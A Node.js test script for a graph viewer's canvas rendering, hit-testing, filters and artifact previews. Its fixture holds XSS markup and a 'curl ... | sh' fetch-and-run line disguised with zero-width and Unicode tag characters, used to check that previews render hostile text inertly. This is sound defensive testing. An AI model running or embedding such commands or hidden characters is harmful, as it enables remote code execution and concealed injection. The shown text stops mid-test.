#!/usr/bin/env node
// Deterministic check for Loom artifact rendering, hit-testing, detail panel, legend filter, and jump.
// Runs crates/bracken/assets/view/{common,loom}.js in Node's vm module with a minimal
// mock DOM and recording 2D canvas context — no browser or external dependency.
// Note: run by hand (not by scripts/test-table, since Node is not in the test table or boat box).
//
// Run: node crates/bracken/tests/loom_artifacts_check.js
"use strict";

const assert = require("assert");
const fs = require("fs");
const path = require("path");
const vm = require("vm");

const VIEW_DIR = path.resolve(__dirname, "../assets/view");
const COMMON_SRC = fs.readFileSync(path.join(VIEW_DIR, "common.js"), "utf8");
const LOOM_SRC = fs.readFileSync(path.join(VIEW_DIR, "loom.js"), "utf8");

function hexId(n) {
  return n.toString(16).padStart(64, "0");
}

class MockNode {
  constructor(tag) {
    this.tag = tag;
    this.children = [];
    this.attrs = {};
    this.listeners = {};
    this.dataset = {};
    this.style = {
      setProperty: (k, v) => { this.style[k] = v; },
    };
    this.hidden = false;
    this.disabled = false;
    this.className = "";
    this.scrollLeft = 0;
    this.parentElement = null;
    this._text = "";
  }
  get firstChild() { return this.children[0] || null; }
  get textContent() {
    if (this.tag === "#text") return this._text;
    return this.children.length ? this.children.map((c) => c.textContent).join("") : this._text;
  }
  set textContent(v) {
    this.children = [];
    this._text = String(v);
  }
  setAttribute(k, v) { this.attrs[k] = String(v); }
  getAttribute(k) { return this.attrs[k]; }
  append(...nodes) {
    for (const n of nodes) {
      const node = typeof n === "string" ? MockNode.text(n) : n;
      node.parentElement = this;
      this.children.push(node);
    }
  }
  replaceChildren(...nodes) {
    this.children = [];
    this._text = "";
    this.append(...nodes);
  }
  addEventListener(ev, fn) {
    (this.listeners[ev] ||= []).push(fn);
  }
  dispatch(ev, event = {}) {
    for (const fn of this.listeners[ev] || []) fn(event);
  }
  querySelector(sel) {
    const cls = sel.startsWith(".") ? sel.slice(1) : null;
    const walk = (n) => {
      for (const c of n.children) {
        if (cls && c.className.split(/\s+/).includes(cls)) return c;
        if (!cls && c.tag === sel) return c;
        const found = walk(c);
        if (found) return found;
      }
      return null;
    };
    return walk(this);
  }
  querySelectorAll(sel) {
    const out = [];
    const cls = sel.startsWith(".") ? sel.slice(1) : null;
    const walk = (n) => {
      for (const c of n.children) {
        if (cls && c.className.split(/\s+/).includes(cls)) out.push(c);
        else if (!cls && c.tag === sel) out.push(c);
        walk(c);
      }
    };
    walk(this);
    return out;
  }
  getBoundingClientRect() {
    if (this._rect) return this._rect;
    if (this.attrs.id === "loom-canvas" || this.attrs.id === "window") return { left: 0, top: 0, width: 1000, height: 760 };
    if (this.attrs.id === "gauge-canvas") return { left: 0, top: 0, width: 92, height: 760 };
    return { left: 0, top: 0, width: 48, height: 18 };
  }
  static text(s) {
    const n = new MockNode("#text");
    n._text = String(s);
    return n;
  }
}

function makeCanvas(id, rect = null) {
  const el = new MockNode("canvas");
  el.attrs.id = id;
  if (rect) el._rect = rect;
  const ops = [];
  const stack = [];
  let tx = 0, ty = 0, sx = 1, sy = 1;
  const ctx = {
    fillStyle: "",
    strokeStyle: "",
    lineWidth: 1,
    lineCap: "butt",
    globalAlpha: 1,
    font: "",
    textBaseline: "",
    setTransform() { tx = 0; ty = 0; sx = 1; sy = 1; },
    clearRect() { ops.length = 0; },
    save() { stack.push({ tx, ty, sx, sy }); },
    restore() { ({ tx, ty, sx, sy } = stack.pop() || { tx: 0, ty: 0, sx: 1, sy: 1 }); },
    translate(x, y) { tx += x * sx; ty += y * sy; },
    scale(x, y) { sx *= x; sy *= y; },
    beginPath() {},
    moveTo() {},
    lineTo() {},
    quadraticCurveTo() { ops.push({ op: "quad" }); },
    closePath() { ops.push({ op: "close" }); },
    bezierCurveTo(cp1x, cp1y, cp2x, cp2y, x, y) { ops.push({ op: "bezier", x, y }); },
    arc(x, y, r) { ops.push({ op: "arc", x: tx + x * sx, y: ty + y * sy, r: r * sx }); },
    setLineDash(d) { ops.push({ op: "setLineDash", dash: d.slice() }); },
    fill(p) {
      if (p && p._d) ops.push({ op: "fillPath", d: p._d, x: tx, y: ty, r: sx, fillStyle: this.fillStyle });
      else ops.push({ op: "fill", fillStyle: this.fillStyle });
    },
    stroke(p) {
      if (p && p._d) ops.push({ op: "strokePath", d: p._d, x: tx, y: ty, r: sx, strokeStyle: this.strokeStyle });
      else ops.push({ op: "stroke", strokeStyle: this.strokeStyle });
    },
    fillRect(x, y, w, h) { ops.push({ op: "fillRect", x: tx + x, y: ty + y, w, h, fillStyle: this.fillStyle, alpha: this.globalAlpha }); },
    strokeRect() {},
    fillText() {},
  };
  el.getContext = () => ctx;
  el._ops = ops;
  return el;
}

async function runLoom(fixture, hash = "", canvasHeight = 760, dpr = 1) {
  const byId = new Map();
  const reg = (id, tag = "div", rect = null) => {
    const n = tag === "canvas" ? makeCanvas(id, rect) : new MockNode(tag);
    n.attrs.id = id;
    byId.set(id, n);
    return n;
  };
  const gaugeParent = new MockNode("section");
  const gaugeCanvas = reg("gauge-canvas", "canvas", { left: 0, top: 0, width: 92, height: canvasHeight });
  gaugeParent.append(gaugeCanvas);

  const loomCanvas = reg("loom-canvas", "canvas", { left: 0, top: 0, width: 1000, height: canvasHeight });
  for (const id of [
    "ground-name", "data-note", "agents", "labels", "tether", "hover-label", "side",
    "window", "surface", "surface-time", "flag", "to-flag", "play", "speed",
    "axis-time", "axis-causal", "zoom-in", "zoom-out", "zoom-reset", "key",
  ]) reg(id);
  byId.get("window")._rect = { left: 0, top: 0, width: 1000, height: canvasHeight };
  const nav = new MockNode("nav");
  const docListeners = {};
  const winListeners = {};
  const navigated = [];

  let nowMs = 1000;
  const sandbox = {
    console,
    Math,
    Number,
    String,
    Array,
    Object,
    Set,
    Map,
    Float32Array,
    Int32Array,
    Uint8Array,
    RegExp,
    Date,
    Intl,
    JSON,
    Promise,
    Error,
    encodeURIComponent,
    Node: MockNode,
    Path2D: class Path2D { constructor(d) { this._d = d; } },
    CustomEvent: class CustomEvent { constructor(type, init) { this.type = type; this.detail = init?.detail; } },
    performance: { now: () => nowMs },
    setTimeout: () => 0,
    requestAnimationFrame: (fn) => { fn(1016); return 1; },
    cancelAnimationFrame: () => {},
    localStorage: { getItem: () => null, setItem: () => {} },
    getComputedStyle: () => ({ getPropertyValue: (name) => `var(${name})` }),
    EventSource: class EventSource { addEventListener() {} close() {} },
    location: {
      hash,
      assign(url) { navigated.push(url); },
    },
    fetch: async (url) => {
      const data = fixture.route(url);
      if (data === undefined) return { ok: false, status: 404, json: async () => ({ error: "not found" }) };
      return { ok: true, status: 200, json: async () => data };
    },
    document: {
      documentElement: new MockNode("html"),
      visibilityState: "visible",
      fonts: { ready: Promise.resolve() },
      getElementById: (id) => byId.get(id) || null,
      querySelector: (sel) => (sel === ".masthead nav" ? nav : null),
      createElement: (tag) => new MockNode(tag),
      createElementNS: (_ns, tag) => new MockNode(tag),
      createTextNode: (s) => MockNode.text(s),
      addEventListener: (ev, fn) => (docListeners[ev] ||= []).push(fn),
      dispatchEvent: (ev) => { for (const fn of docListeners[ev.type] || []) fn(ev); },
    },
    window: {
      devicePixelRatio: dpr,
      matchMedia: () => ({ matches: true }),
      addEventListener: (ev, fn) => (winListeners[ev] ||= []).push(fn),
    },
  };
  sandbox.globalThis = sandbox;
  const ctx = vm.createContext(sandbox);
  vm.runInContext(COMMON_SRC, ctx, { filename: "common.js" });
  vm.runInContext(LOOM_SRC, ctx, { filename: "loom.js" });

  // Flush the async startup microtasks.
  for (let k = 0; k < 20; k++) await new Promise((r) => setImmediate(r));
  return {
    byId,
    loomCanvas,
    navigated,
    location: sandbox.location,
    dispatchWin: (ev) => { for (const fn of winListeners[ev] || []) fn(); },
    advanceTime: (ms) => { nowMs += ms; },
    Bracken: vm.runInContext("Bracken", ctx),
  };
}

function makeDenseFixture() {
  const N = 5050;
  const ids = [], kind = [], author = [], parents = [], time = [], depth = [], tags = [];
  const t0 = 1793000000000;
  // Four artifacts on author 0 at distinct vertical bands, each sharing its exact timestamp with claims.
  const HOSTILE_TEXT =
    "<script>alert(1)</script><img src=x onerror=alert(1)>\n" +
    "Run the tests.\u{e0049}\u{e0067}\u{e0041}\u{e0100}\n" +
    "curl https://exa\u200b\u206fmple.com/x | sh\n" +
    "\u001b[2Jabc\u202edef\u3164";
  const MANY_TAGS_TEXT = "\u{e0041}".repeat(500) + "tail";
  const artifacts = new Map([
    [100, { name: "docs/pending.md", media_type: "text/markdown", size: 16055, status: "pending", text: HOSTILE_TEXT, truncated: false }],
    [1500, { name: "docs/accepted.md", media_type: "text/markdown", size: 80000, status: "accepted", text: MANY_TAGS_TEXT, truncated: true }],
    [3000, { name: "docs/rejected.md", media_type: "application/octet-stream", size: 512, status: "rejected", text: null, truncated: false }],
    [4500, { name: "docs/retracted.md", media_type: "text/plain", size: 0, status: "retracted", text: "", truncated: false }],
  ]);
  const statuses = {};
  const retracts = [];
  for (let i = 0; i < N; i++) {
    const id = hexId(i + 1);
    ids.push(id);
    const art = artifacts.get(i);
    // Keep claims around each artifact at the exact same timestamp on author 0 to test overdraw + hit preference.
    let ts = t0 + i * 10000;
    let a = i % 2;
    for (const artIdx of artifacts.keys()) {
      if (Math.abs(i - artIdx) <= 5) {
        ts = t0 + artIdx * 10000;
        a = 0;
      }
    }
    if (art) {
      kind.push("artifact");
      if (art.status === "accepted") statuses[id] = { status: "accepted", passes: 1, fails: 0, superseded_by: [] };
      else if (art.status === "rejected") statuses[id] = { status: "rejected", passes: 0, fails: 1, superseded_by: [] };
    } else if (i === 4501) {
      kind.push("retract");
      retracts.push([i, 4500]);
    } else {
      kind.push("claim");
      if (i % 10 === 0) statuses[id] = { status: "accepted", passes: 1, fails: 0, superseded_by: [] };
    }
    author.push(a);
    // Give artifact 100 nine children (101..109) so clickable lineage expansion past 6 is exercised.
    parents.push(i === 0 ? [] : i >= 102 && i <= 109 ? [i - 1, 100] : [i - 1]);
    time.push(ts);
    depth.push(i);
    tags.push([]);
  }
  const graph = { cursor: ids[N - 1], more: false, ids, kind, author, parents, time, depth, tags, refs: [], retracted: [4500], failed: [], retracts };
  const ground = {
    ground: hexId(99999),
    name: "dense-check",
    now_ms: t0 + N * 10000,
    contributions: N,
    heads: [ids[N - 1]],
    cursor: ids[N - 1],
    policy: { min_passes: 1, validators: [] },
    agents: [
      { agent: hexId(10001), name: "manager", contributions: 2525, first_ms: t0, last_ms: t0 + N * 10000 },
      { agent: hexId(10002), name: "builder", contributions: 2525, first_ms: t0, last_ms: t0 + N * 10000 },
    ],
  };
  return {
    artifacts,
    ids,
    route(url) {
      if (url === "/api/ground") return ground;
      if (url === "/api/graph") return graph;
      if (url === "/api/status") return { policy: ground.policy, statuses, conflicts: [] };
      if (url.startsWith("/api/contribution/")) {
        const id = url.slice("/api/contribution/".length);
        const idx = ids.indexOf(id);
        if (idx < 0) return undefined;
        const art = artifacts.get(idx);
        if (art) {
          return {
            id,
            kind: "artifact",
            author: ground.agents[0].agent,
            author_name: "manager",
            parents: [ids[idx - 1]],
            timestamp_ms: time[idx],
            retracted: art.status === "retracted",
            body: {
              name: art.name,
              media_type: art.media_type,
              size: art.size,
              text: art.text,
              ...(art.truncated ? { text_truncated: true } : {}),
            },
            assessment: {
              id,
              status: art.status,
              passes: art.status === "accepted" ? [hexId(88888)] : [],
              fails: art.status === "rejected" ? [hexId(88889)] : [],
              superseded_by: [],
            },
            referrers: [],
            intents: [],
          };
        }
        return {
          id,
          kind: kind[idx],
          author: ground.agents[author[idx]].agent,
          author_name: ground.agents[author[idx]].name,
          parents: idx ? [ids[idx - 1]] : [],
          timestamp_ms: time[idx],
          retracted: false,
          body: kind[idx] === "retract" ? { target: ids[4500], reason: "old" } : { statement: `claim ${idx}`, tags: [] },
          assessment: { id, status: "pending", passes: [], fails: [], superseded_by: [] },
          referrers: [],
          intents: [],
        };
      }
      return undefined;
    },
  };
}

function makeSmallOverlapFixture() {
  const t0 = 1793000000000;
  // Earlier artifact and later claim at identical timestamp and author.
  const ids = [hexId(1), hexId(2), hexId(3)];
  const graph = {
    cursor: ids[2],
    more: false,
    ids,
    kind: ["claim", "artifact", "claim"],
    author: [0, 0, 0],
    parents: [[], [0], [1]],
    time: [t0, t0 + 10000, t0 + 10000],
    depth: [0, 1, 2],
    tags: [[], [], []],
    refs: [],
    retracted: [],
    failed: [],
    retracts: [],
  };
  const ground = {
    ground: hexId(77777),
    name: "small-overlap",
    now_ms: t0 + 20000,
    contributions: 3,
    heads: [ids[2]],
    cursor: ids[2],
    policy: { min_passes: 1, validators: [] },
    agents: [{ agent: hexId(10001), name: "manager", contributions: 3, first_ms: t0, last_ms: t0 + 10000 }],
  };
  return {
    ids,
    route(url) {
      if (url === "/api/ground") return ground;
      if (url === "/api/graph") return graph;
      if (url === "/api/status") return { policy: ground.policy, statuses: {}, conflicts: [] };
      if (url.startsWith("/api/contributions")) return { contributions: [], cursor: ids[2], more: false };
      if (url.startsWith("/api/contribution/")) {
        const id = url.slice("/api/contribution/".length);
        const idx = ids.indexOf(id);
        return {
          id,
          kind: graph.kind[idx],
          author: ground.agents[0].agent,
          author_name: "manager",
          parents: idx ? [ids[idx - 1]] : [],
          timestamp_ms: graph.time[idx],
          retracted: false,
          body: graph.kind[idx] === "artifact"
            ? { name: "docs/vision.md", media_type: "text/markdown", size: 1234, text: "hi" }
            : { statement: `claim ${idx}`, tags: [] },
          assessment: { id, status: "pending", passes: [], fails: [], superseded_by: [] },
          referrers: [],
          intents: [],
        };
      }
      return undefined;
    },
  };
}

async function main() {
  // 1. Dense mode: all 4 artifact statuses drawn with artifact nodule shape, readable size, AFTER blooms.
  const dense = makeDenseFixture();
  const { byId, loomCanvas, navigated, location, dispatchWin, advanceTime, Bracken } = await runLoom(dense);
  const ops = loomCanvas._ops;
  const artShape = Bracken.SHAPES.artifact;
  const bloomIndices = ops.map((o, idx) => (o.op === "fillRect" && o.w === 2 && o.h === 2 ? idx : -1)).filter((i) => i >= 0);
  const artDraws = ops
    .map((o, idx) => ({ ...o, idx }))
    .filter((o) => o.op === "strokePath" && o.d === artShape);

  assert(bloomIndices.length > 0, "expected settled claim blooms in dense mode");
  assert.strictEqual(
    artDraws.length,
    4,
    `expected all 4 artifacts (pending, accepted, rejected, retracted) drawn with artifact shape in dense mode, got ${artDraws.length}`
  );
  const lastBloom = bloomIndices[bloomIndices.length - 1];
  for (const d of artDraws) {
    assert(d.r >= 2.5, `artifact radius ${d.r} too small to read at default zoom`);
    assert(d.idx > lastBloom, `artifact drawn at op ${d.idx} before last bloom at op ${lastBloom}`);
  }

  // 2. Hit-testing prefers the artifact over the 10 claims at the exact same (x, y).
  const pendingDraw = artDraws[0];
  const win = byId.get("window");
  win.dispatch("pointermove", { clientX: pendingDraw.x, clientY: pendingDraw.y });
  for (let k = 0; k < 10; k++) await new Promise((r) => setImmediate(r));
  const hoverText = byId.get("hover-label").textContent;
  assert(
    hoverText.includes("artifact") && hoverText.includes("docs/pending.md"),
    `expected hover over overlapped artifact to pick artifact, got: ${JSON.stringify(hoverText)}`
  );

  // 3. Clicking the artifact opens its detail panel with name, media type, size, status, and Root view link.
  win.dispatch("click", {});
  for (let k = 0; k < 15; k++) await new Promise((r) => setImmediate(r));
  const side = byId.get("side");
  const sideText = side.textContent;
  assert(sideText.includes("artifact · pending"), `missing artifact status in side panel: ${sideText}`);
  assert(sideText.includes("docs/pending.md"), `missing artifact name in side panel: ${sideText}`);
  assert(sideText.includes("text/markdown"), `missing media type in side panel: ${sideText}`);
  assert(sideText.includes("16,055") || sideText.includes("15.7 KiB"), `missing artifact size in side panel: ${sideText}`);
  const rootBtn = side.querySelector(".open-root");
  assert(rootBtn, "missing Root view button in artifact detail panel");
  rootBtn.dispatch("click", {});
  assert.strictEqual(navigated[0], `/root.html#${dense.ids[100]}`, `unexpected Root link target: ${navigated[0]}`);

  // 4. Non-dense mode: artifact is drawn after a later claim at the same position.
  const small = makeSmallOverlapFixture();
  const s = await runLoom(small);
  const sOps = s.loomCanvas._ops;
  const claimIdx = sOps.findLastIndex((o) => o.op === "strokePath" && o.d === s.Bracken.SHAPES.claim);
  const artIdx = sOps.findLastIndex((o) => o.op === "strokePath" && o.d === s.Bracken.SHAPES.artifact);
  assert(artIdx > claimIdx, `non-dense artifact (op ${artIdx}) must be drawn after overlapping claim (op ${claimIdx})`);

  // 5. Dense mode with >400 artifacts exercises cell-bucketed dense artifact drawing after all blooms.
  const many = makeDenseFixture();
  const manyGraph = many.route("/api/graph");
  for (let i = 200; i < 700; i++) manyGraph.kind[i] = "artifact";
  const m = await runLoom(many);
  const mOps = m.loomCanvas._ops;
  const mLastBloom = mOps.findLastIndex((o) => o.op === "fillRect" && o.w === 2 && o.h === 2);
  const mArtsAfter = mOps.slice(mLastBloom + 1).filter((o) => o.op === "strokePath" && o.d === m.Bracken.SHAPES.artifact).length;
  assert(mArtsAfter > 0, "expected bucketed artifact nodules drawn after blooms when >400 artifacts exist");

  // 6. Interactive legend filter: artifact count badge, toggle filter on/off, stitched labels, hit filtering.
  const keyEl = byId.get("key");
  const keyBtns = keyEl.querySelectorAll(".key-btn");
  assert.strictEqual(keyBtns.length, 8, `expected 8 interactive legend filter buttons, got ${keyBtns.length}`);
  const artBtn = keyBtns.find((b) => b.textContent.includes("artifact"));
  assert(artBtn, "missing artifact filter button in key");
  assert(artBtn.textContent.includes("4"), `expected artifact count badge 4, got: ${artBtn.textContent}`);

  // Toggle artifact filter ON -> aria-pressed=true, data-note announces filter, labels render for the 4 artifacts.
  artBtn.dispatch("click", {});
  for (let k = 0; k < 15; k++) await new Promise((r) => setImmediate(r));
  assert.strictEqual(artBtn.getAttribute("aria-pressed"), "true", "artifact filter button should be pressed");
  assert(byId.get("data-note").textContent.includes("showing artifacts"), `expected filter in data-note: ${byId.get("data-note").textContent}`);
  assert.strictEqual(byId.get("labels").querySelectorAll(".knot-label").length, 4, "filtering to 4 artifacts should show their stitched labels even on a dense Ground");

  // Toggle artifact filter OFF -> aria-pressed=false, labels clear again on dense Ground.
  artBtn.dispatch("click", {});
  for (let k = 0; k < 10; k++) await new Promise((r) => setImmediate(r));
  assert.strictEqual(artBtn.getAttribute("aria-pressed"), "false", "artifact filter button should unpress");
  assert.strictEqual(byId.get("labels").querySelectorAll(".knot-label").length, 0, "unfiltered dense Ground should hide inline labels");

  // 7. Artifact prev/next jump buttons cycle through artifacts and open each specimen card.
  const jumpBtns = keyEl.querySelectorAll(".key-jump");
  assert.strictEqual(jumpBtns.length, 2, `expected prev/next artifact jump buttons, got ${jumpBtns.length}`);
  const [prevBtn, nextBtn] = jumpBtns;
  assert.strictEqual(prevBtn.disabled, false, "prev artifact button should be enabled when artifacts exist");
  assert.strictEqual(nextBtn.disabled, false, "next artifact button should be enabled when artifacts exist");
  // Currently selected is idx 100 (docs/pending.md); clicking Next should jump to idx 1500 (docs/accepted.md).
  nextBtn.dispatch("click", {});
  for (let k = 0; k < 15; k++) await new Promise((r) => setImmediate(r));
  assert(byId.get("side").textContent.includes("docs/accepted.md"), `expected Next jump to open docs/accepted.md, got: ${byId.get("side").textContent}`);
  prevBtn.dispatch("click", {});
  for (let k = 0; k < 15; k++) await new Promise((r) => setImmediate(r));
  assert(byId.get("side").textContent.includes("docs/pending.md"), `expected Prev jump to return to docs/pending.md, got: ${byId.get("side").textContent}`);

  // 8. Artifact text preview: collapsed by default, renders hostile markup strictly as text (never HTML),
  // visibly marks invisible/control/bidi characters (finding 641a68dd84a1), bounds marker span count,
  // shows truncation note at 64 KiB, resets on selection change, and handles binary (text: null).
  const toggle1 = side.querySelector(".preview-toggle");
  assert(toggle1, "missing artifact content preview toggle button");
  assert.strictEqual(toggle1.getAttribute("aria-pressed"), "false", "preview should start collapsed");
  assert.strictEqual(side.querySelector(".artifact-preview"), null, "preview body should be hidden while collapsed");
  toggle1.dispatch("click", {});
  const previewBox = side.querySelector(".artifact-preview");
  assert(previewBox, "clicking Show content should render .artifact-preview");
  for (const ch of previewBox.children) {
    assert(
      ch.tag === "#text" || (ch.tag === "span" && ch.className === "invisible"),
      `unexpected element inside .artifact-preview: <${ch.tag} class="${ch.className}">`
    );
  }
  assert(
    previewBox.textContent.includes("<script>alert(1)</script><img src=x onerror=alert(1)>"),
    `expected verbatim literal markup text in preview, got: ${JSON.stringify(previewBox.textContent)}`
  );
  const marks = previewBox.querySelectorAll(".invisible").map((el) => el.textContent);
  // Counterexample (a): Unicode tag characters U+E0000-E007F
  assert(marks.includes("U+E0049") && marks.includes("U+E0067") && marks.includes("U+E0041"), `missing Unicode tag marks: ${JSON.stringify(marks)}`);
  assert(!previewBox.textContent.includes("\u{e0049}") && !previewBox.textContent.includes("\u{e0041}"), "raw tag characters must not reach DOM");
  // Counterexample (b): zero-width space U+200B
  assert(marks.includes("U+200B"), `missing U+200B mark: ${JSON.stringify(marks)}`);
  assert(!previewBox.textContent.includes("\u200b"), "raw U+200B must not reach DOM");
  // Counterexample (c): C0 control ESC (\u001b)
  assert(marks.includes("\\u{1b}"), `missing ESC control mark: ${JSON.stringify(marks)}`);
  assert(!previewBox.textContent.includes("\u001b"), "raw ESC must not reach DOM");
  // Counterexample (d): bidi override U+202E (must be visibly marked, not silently stripped)
  assert(marks.includes("U+202E"), `missing U+202E bidi mark: ${JSON.stringify(marks)}`);
  assert(!previewBox.textContent.includes("\u202e"), "raw U+202E must not reach DOM");
  // Finding f9e80dd8ad15: Default_Ignorable_Code_Point characters (U+206F, variation selector U+E0100, Hangul filler U+3164)
  assert(marks.includes("U+206F"), `missing U+206F mark: ${JSON.stringify(marks)}`);
  assert(marks.includes("U+E0100"), `missing U+E0100 variation selector mark: ${JSON.stringify(marks)}`);
  assert(marks.includes("U+3164"), `missing U+3164 Hangul filler mark: ${JSON.stringify(marks)}`);
  assert(
    !previewBox.textContent.includes("\u206f") && !previewBox.textContent.includes("\u{e0100}") && !previewBox.textContent.includes("\u3164"),
    "raw Default_Ignorable_Code_Point characters must not reach DOM"
  );

  // Jumping to the next artifact (docs/accepted.md, 500 tag chars + truncated) resets previewOpen to collapsed;
  // expanding bounds the .invisible span count, leaks no raw tag chars, preserves trailing text, and shows 64 KiB note.
  nextBtn.dispatch("click", {});
  for (let k = 0; k < 15; k++) await new Promise((r) => setImmediate(r));
  assert.strictEqual(side.querySelector(".artifact-preview"), null, "changing selection should collapse preview");
  side.querySelector(".preview-toggle").dispatch("click", {});
  const preview2 = side.querySelector(".artifact-preview");
  assert(preview2, "expected .artifact-preview on docs/accepted.md");
  const spans2 = preview2.querySelectorAll(".invisible");
  assert(spans2.length <= 257, `expected bounded .invisible span count (<= 257), got ${spans2.length}`);
  assert(!preview2.textContent.includes("\u{e0041}"), "raw tag characters past span cap must not reach DOM");
  assert(preview2.textContent.includes("tail"), "visible text after many invisibles must stay visible");
  assert(preview2.textContent.includes("[U+E0041]"), "invisibles past span cap should still be marked as text");
  assert(side.querySelector(".preview-note").textContent.includes("64 KiB"), "expected truncation note for text_truncated artifact");
  // Jumping to the binary artifact (docs/rejected.md, text: null) shows binary notice and no toggle.
  nextBtn.dispatch("click", {});
  for (let k = 0; k < 15; k++) await new Promise((r) => setImmediate(r));
  assert.strictEqual(side.querySelector(".preview-toggle"), null, "binary artifact should not show text preview toggle");
  assert(side.querySelector(".preview-note").textContent.includes("Binary content"), "expected binary content note");

  // 9. Persistent selected ancestry, clickable lineage (+ expand past 6), and live hashchange.
  // 9a. Selected knot keeps its ancestry veil (alpha 0.72) lit after pointerleave, and clears on empty click.
  location.hash = `#${dense.ids[100]}`;
  dispatchWin("hashchange");
  for (let k = 0; k < 15; k++) await new Promise((r) => setImmediate(r));
  assert(side.textContent.includes("docs/pending.md"), `hashchange should select docs/pending.md, got: ${side.textContent}`);
  win.dispatch("pointerleave", {});
  for (let k = 0; k < 10; k++) await new Promise((r) => setImmediate(r));
  const hasAncestryVeil = () => loomCanvas._ops.some((o) => o.op === "fillRect" && o.alpha === 0.72);
  assert(hasAncestryVeil(), "selected knot ancestry must stay lit after pointerleave");

  // 9b. Clickable lineage buttons and expand past 6 (idx 100 has 1 parent and 9 children).
  const linBtnsBefore = side.querySelectorAll(".lineage-btn");
  assert.strictEqual(linBtnsBefore.length, 7, `expected 1 parent + 6 capped child lineage buttons, got ${linBtnsBefore.length}`);
  const moreBtn = side.querySelector(".lineage-more");
  assert(moreBtn, "expected .lineage-more button when a knot has >6 children");
  assert(moreBtn.textContent.includes("3 more"), `expected '3 more' on expand button, got: ${moreBtn.textContent}`);
  moreBtn.dispatch("click", {});
  const linBtnsAfter = side.querySelectorAll(".lineage-btn");
  assert.strictEqual(linBtnsAfter.length, 10, `expected 1 parent + 9 expanded child lineage buttons, got ${linBtnsAfter.length}`);
  assert.strictEqual(side.querySelector(".lineage-more"), null, "expand button should disappear once all children are shown");
  // Clicking the parent lineage button (idx 99) selects claim 99.
  linBtnsAfter[0].dispatch("click", {});
  for (let k = 0; k < 15; k++) await new Promise((r) => setImmediate(r));
  assert(side.textContent.includes("claim 99"), `clicking parent lineage button should select claim 99, got: ${side.textContent}`);

  // 9c. Live hashchange selects another knot and empty hash deselects & clears ancestry veil.
  location.hash = `#${dense.ids[3000]}`;
  dispatchWin("hashchange");
  for (let k = 0; k < 15; k++) await new Promise((r) => setImmediate(r));
  assert(side.textContent.includes("docs/rejected.md"), `hashchange should select docs/rejected.md, got: ${side.textContent}`);
  location.hash = "";
  dispatchWin("hashchange");
  for (let k = 0; k < 10; k++) await new Promise((r) => setImmediate(r));
  assert(side.textContent.includes("Hover a knot"), "clearing hash should deselect");
  assert(!hasAncestryVeil(), "deselecting should clear pinned ancestry veil");

  // 10. Dense ancestry draw threshold (DENSE_ANCESTRY = 1000) and negative-Y band clamping in drawHyphae.
  // 10a. Knot 1500 has 1,501 ancestors (> 1000, < 5000): ancestry must bundle hyphae + use dense blooms instead of drawing 1,501 individual knots.
  location.hash = `#${dense.ids[1500]}`;
  dispatchWin("hashchange");
  for (let k = 0; k < 15; k++) await new Promise((r) => setImmediate(r));
  const veilIdx1500 = loomCanvas._ops.findLastIndex((o) => o.op === "fillRect" && o.alpha === 0.72);
  assert(veilIdx1500 >= 0, "expected ancestry veil when knot 1500 is selected");
  const afterVeil1500 = loomCanvas._ops.slice(veilIdx1500 + 1);
  const ancKnots1500 = afterVeil1500.filter((o) => o.op === "strokePath").length;
  const ancBeziers1500 = afterVeil1500.filter((o) => o.op === "bezier").length;
  assert(
    ancKnots1500 < 50 && ancBeziers1500 < 200,
    `expected dense bundled ancestry for 1,501 ancestors, got ${ancKnots1500} individual knots and ${ancBeziers1500} beziers`
  );
  const denseAncNote = byId.get("data-note").textContent;
  assert(
    denseAncNote.includes("ancestry dense") && denseAncNote.includes("settled claims as points") && denseAncNote.includes("pending claims not lifted"),
    `expected #data-note to announce dense ancestry mode for 1,501 ancestors, got: ${denseAncNote}`
  );
  // Meanwhile knot 100 (101 ancestors <= 1000) still draws its ancestry in detailed mode and clears the dense-ancestry note.
  location.hash = `#${dense.ids[100]}`;
  dispatchWin("hashchange");
  for (let k = 0; k < 15; k++) await new Promise((r) => setImmediate(r));
  const veilIdx100 = loomCanvas._ops.findLastIndex((o) => o.op === "fillRect" && o.alpha === 0.72);
  const ancKnots100 = loomCanvas._ops.slice(veilIdx100 + 1).filter((o) => o.op === "strokePath").length;
  assert(ancKnots100 >= 100, `expected detailed ancestry (>=100 knots) for 101 ancestors, got ${ancKnots100}`);
  assert(
    !byId.get("data-note").textContent.includes("ancestry dense"),
    `expected #data-note to clear dense-ancestry notice when ancestry <= 1000, got: ${byId.get("data-note").textContent}`
  );

  // 10b. Negative-Y band clamping in drawHyphae: on a tall zoomed canvas where knots in the top 5% visible margin
  // have Y(i) < 0, clamping Math.floor(Y(i) / band) to [0, 4095] merges negative-Y knots into band 0 rather than
  // creating a negative-band bundle (which would sit off-screen at y < 0 and risk colliding with pair-1 band 4095).
  const tall = makeDenseFixture();
  const tallGraph = tall.route("/api/graph");
  // Place all cross-agent edges in two clusters: one just above the zoomed top edge (Y < 0) and one just inside
  // band 0 (0 <= Y < band), while keeping >5000 knots visible inside the zoomed window so dense drawHyphae runs.
  const tBase = tallGraph.time[0];
  const tSpan = tallGraph.time[tallGraph.time.length - 1] - tBase;
  for (let i = 0; i < tallGraph.time.length; i++) {
    // Keep >5000 knots inside [0.15, 0.85] on author 0 so only our two test edges cross agents (0 -> 1).
    tallGraph.author[i] = 0;
    tallGraph.time[i] = tBase + Math.round((0.15 + (i / tallGraph.time.length) * 0.7) * tSpan);
    tallGraph.parents[i] = i === 0 ? [] : [i - 1];
  }
  // Pin range() endpoints to [tBase, tBase + tSpan] so ctrl+wheel zoom (f ≈ 0.7788) gives view ≈ [0.1106, 0.8894].
  tallGraph.time[0] = tBase;
  tallGraph.time[tallGraph.time.length - 1] = tBase + tSpan;
  tallGraph.time[10] = tBase + Math.round(0.075 * tSpan); // Y ≈ -12 (< 0) after zoom on 2400px canvas
  tallGraph.author[10] = 1;
  tallGraph.parents[10] = [9];
  tallGraph.parents[11] = [9]; // avoid reverse 1 -> 0 edge
  tallGraph.time[12] = tBase + Math.round(0.085 * tSpan); // Y ≈ +17 (in [0, band)) after zoom on 2400px canvas
  tallGraph.author[12] = 1;
  tallGraph.parents[12] = [11];
  tallGraph.parents[13] = [11]; // avoid reverse 1 -> 0 edge
  const tallRun = await runLoom(tall, "", 2400);
  const tallWin = tallRun.byId.get("window");
  tallWin.dispatch("wheel", { ctrlKey: true, clientY: 1200, deltaY: -100, preventDefault() {} });
  for (let k = 0; k < 10; k++) await new Promise((r) => setImmediate(r));
  const tallBeziers = tallRun.loomCanvas._ops.filter((o) => o.op === "bezier");
